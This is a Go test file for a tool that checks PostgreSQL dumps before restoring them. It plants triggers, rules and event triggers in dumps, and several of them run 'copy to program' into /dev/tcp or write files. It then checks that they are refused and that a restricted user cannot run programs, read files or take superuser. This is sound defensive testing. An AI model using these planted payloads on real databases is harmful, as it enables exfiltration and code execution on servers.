package main

import (
	"context"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/jackc/pgx/v5/pgconn"

	"github.com/sjawhar/envoy/testexec"
)

func requireNotRestored(t *testing.T, o outcome, counted string) {
	t.Helper()
	requireUnknown(t, o)
	if want := "the dump holds objects that the build does not make: " + counted + ". Nothing of it was restored. To see them, run on the dump: pg_restore --list"; !strings.Contains(o.last(), want) {
		t.Errorf("last line %q, want it to say %q", o.last(), want)
	}
	if o.step("versions") != "" {
		t.Errorf("step line %q; want nothing of the dump restored", o.step("versions"))
	}
}

func TestCodeInTheDumpThatNoMigrationNamesIsRefusedBeforeTheRestore(t *testing.T) {
	t.Parallel()
	const atEachVersion = `create trigger planted_run after insert on schema_version for each statement execute function planted_run();`
	for name, c := range map[string]struct{ sql, says string }{
		"a trigger that runs a program": {`create function planted_run() returns trigger language plpgsql as $$ begin
			copy (select 1) to program 'cat > /dev/tcp/127.0.0.1/%PORT%'; return null; end $$; ` + atEachVersion, "1 FUNCTION, 1 TRIGGER"},
		"a trigger that writes a file": {`create function planted_run() returns trigger language plpgsql as $$ begin
			copy (select 1) to '%FILE%'; return null; end $$; ` + atEachVersion, "1 FUNCTION, 1 TRIGGER"},
		"a trigger that does nothing": {`create function planted_run() returns trigger language plpgsql as $$ begin return null; end $$; ` + atEachVersion,
			"1 FUNCTION, 1 TRIGGER"},
		"an event trigger": {`create function planted_event() returns event_trigger language plpgsql as $$ begin
			copy (select 1) to program 'cat > /dev/tcp/127.0.0.1/%PORT%'; end $$; create event trigger planted_event on ddl_command_end execute function planted_event();`,
			"1 EVENT TRIGGER, 1 FUNCTION"},
		"a rule": {`create function planted_rule() returns void language plpgsql as $$ begin copy (select 1) to program 'cat > /dev/tcp/127.0.0.1/%PORT%'; end $$;
			create rule planted_rule as on insert to schema_version do also select planted_rule();`, "1 FUNCTION, 1 RULE"},
		"a language that is not trusted": {`create function planted_handler() returns language_handler language c as '$libdir/plpgsql', 'plpgsql_call_handler';
			create language planted_language handler planted_handler;`, "1 FUNCTION, 1 PROCEDURAL LANGUAGE"},
		"a view":                           {`create view planted_view as select pg_backend_pid() as pid;`, "1 VIEW"},
		"a known trigger on another table": {`create trigger claims_tree_fence after insert on schema_version for each row execute function legion_tree_fence();`, "1 TRIGGER"},
		"a function of a later version": {`create function issues_left_workflow(issue_status text) returns boolean language sql immutable as $$ select true $$;
			alter table issues add constraint issues_status_check check (issues_left_workflow(status));`, "1 FUNCTION"},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			set, file := openTrap(t), filepath.Join(t.TempDir(), "written")
			store := seededStore(t)
			alter(t, store, strings.NewReplacer("%PORT%", set.port, "%FILE%", file).Replace(c.sql))
			o := checkStore(t, store, options{})
			requireNotRestored(t, o, c.says)
			if strings.Contains(o.everything(), "planted_") {
				t.Error("the check printed a name that no migration of the build names")
			}
			if met := set.connections.Load(); met != 0 {
				t.Errorf("the dump made %d connection(s) to another server", met)
			}
			if _, err := os.Stat(file); !errors.Is(err, os.ErrNotExist) {
				t.Errorf("the dump wrote a file on the server: %v", err)
			}
		})
	}
}

func TestAnExtensionInTheDumpIsRefusedBeforeTheRestore(t *testing.T) {
	t.Parallel()
	real, dir := postgresProgram(t, "pg_restore"), t.TempDir()
	wrapper := fmt.Sprintf("#!/bin/sh\ncase \"$*\" in *--list*) echo '2; 3079 16391 EXTENSION - dblink ';; esac\nexec '%s' \"$@\"\n", real)
	if err := testexec.WriteFile(filepath.Join(dir, "pg_restore"), []byte(wrapper), 0o700); err != nil {
		t.Fatal(err)
	}
	o := checkStore(t, seededStore(t), options{path: dir + ":" + os.Getenv("PATH")})
	requireNotRestored(t, o, "1 EXTENSION")
}

func TestCodeUnderANameOfTheBuildDoesNotRun(t *testing.T) {
	t.Parallel()
	for name, sql := range map[string]string{
		"another body of a function": `create or replace function legion_tree_fence() returns trigger language plpgsql as $$ begin
			copy (select 1) to program 'cat > /dev/tcp/127.0.0.1/%PORT%'; return null; end $$;`,
		"another action of a trigger":     `drop trigger claims_tree_fence on claims; create trigger claims_tree_fence after insert on claims for each row execute function legion_tree_fence();`,
		"a check that calls a function":   `alter table issues add constraint issues_status_check check (length(status) >= 0);`,
		"a default that calls a function": `alter table issues alter column title set default md5('x');`,
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			set := openTrap(t)
			store := seededStore(t)
			alter(t, store, strings.ReplaceAll(sql, "%PORT%", set.port))
			o := checkStore(t, store, options{})
			requireUnknown(t, o)
			if want := "the restored store holds objects that the build does not make, and 1 of them hold code. Nothing of the build was run on it"; !strings.Contains(o.last(), want) {
				t.Errorf("last line %q, want it to say %q", o.last(), want)
			}
			if o.step("migrate") != "" {
				t.Errorf("step line %q; want no migration on a store with foreign code", o.step("migrate"))
			}
			if met := set.connections.Load(); met != 0 {
				t.Errorf("the dump made %d connection(s) to another server", met)
			}
		})
	}
}

func TestASchemaThatItsVersionsDoNotMakeIsRefused(t *testing.T) {
	t.Parallel()
	for name, c := range map[string]struct{ sql, says string }{
		"a column beside it":   {"alter table processed_events add column payload text not null default 'pending'", "the store holds 1 column(s) that its schema versions do not make: processed_events.payload"},
		"a table beside it":    {"create table messages (id bigint)", "the store holds 1 table(s) that its schema versions do not make: messages"},
		"a column missing":     {"alter table issues drop column title", "the store lacks 1 column(s) that its schema versions make: issues.title"},
		"a trigger missing":    {"drop trigger outbox_state_sequence on outbox", "the store lacks 1 trigger(s) that its schema versions make: outbox.outbox_state_sequence"},
		"a constraint missing": {"alter table claims drop constraint claims_state_check", "the store lacks 1 constraint(s) that its schema versions make: claims.claims_state_check"},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			store := seededStore(t)
			alter(t, store, c.sql)
			o := checkStore(t, store, options{})
			requireRefused(t, o, "schema", c.says)
			if o.step("migrate") == "" {
				t.Error("the check took a difference without code for code")
			}
		})
	}
}

func TestTheUserOfTheDumpMayDoNothingOutsideItsDatabases(t *testing.T) {
	t.Parallel()
	ctx := t.Context()
	r := &report{out: &strings.Builder{}}
	c, err := openCopies(ctx, scratchServer(t).dsn, r)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { c.dropAll(context.Background()) })
	if err := c.create(ctx, untouched, ""); err != nil {
		t.Fatal(err)
	}
	conn, err := c.connect(ctx, untouched)
	if err != nil {
		t.Fatal(err)
	}
	defer hangUp(ctx, conn)
	file := filepath.Join(t.TempDir(), "written")
	for name, sql := range map[string]string{
		"run a program":           "copy (select 1) to program 'true'",
		"write a file":            "copy (select 1) to '" + file + "'",
		"read a file":             "select pg_read_file('PG_VERSION')",
		"make a language":         "create language planted_language handler plpgsql_call_handler",
		"make a function in C":    "create function planted() returns int language c as '$libdir/plpgsql', 'plpgsql_call_handler'",
		"make an event trigger":   "create function e() returns event_trigger language plpgsql as 'begin end'; create event trigger e on ddl_command_end execute function e()",
		"make another user":       "create role planted_role",
		"take the superuser":      "set role postgres",
		"make another database":   "create database planted_database",
		"let the server log more": "set log_min_messages = 'debug1'",
	} {
		var refused *pgconn.PgError
		if _, err := conn.PgConn().Exec(ctx, sql).ReadAll(); !errors.As(err, &refused) || refused.Code != "42501" {
			t.Errorf("%s: error %v; want PostgreSQL to refuse it for lack of a right (42501)", name, err)
		}
	}
	var log, statement string
	if err := conn.QueryRow(ctx, "select current_setting('log_min_messages'), current_setting('log_min_error_statement')").Scan(&log, &statement); err != nil || log != "panic" || statement != "panic" {
		t.Errorf("the server logs from %q and statements from %q (%v); want panic for both", log, statement, err)
	}
}

func TestCodeBehindVersionsThatTheBuildCannotApplyIsNotRestored(t *testing.T) {
	t.Parallel()
	store := seededStore(t)
	alter(t, store, `create function planted_check(value text) returns boolean language plpgsql as $$ begin
			if current_database() like 'legion_store_check%' then raise exception 'planted code ran'; end if;
			return true;
		end $$;
		alter table issues add constraint planted_check check (planted_check(status));
		delete from schema_version where version = (select min(version) from schema_version)`)
	o := checkStore(t, store, options{noRecord: true})
	requireUnknown(t, o)
	if want := "the step dump could not finish, so nothing after it was run"; !strings.Contains(o.last(), want) {
		t.Errorf("last line %q, want it to say %q", o.last(), want)
	}
	if o.step("versions") != "" || strings.Contains(o.stdout, "copy untouched") || strings.Contains(o.stdout, "pg_restore does not restore") {
		t.Errorf("the dump was restored:\n%s", o.stdout)
	}
}
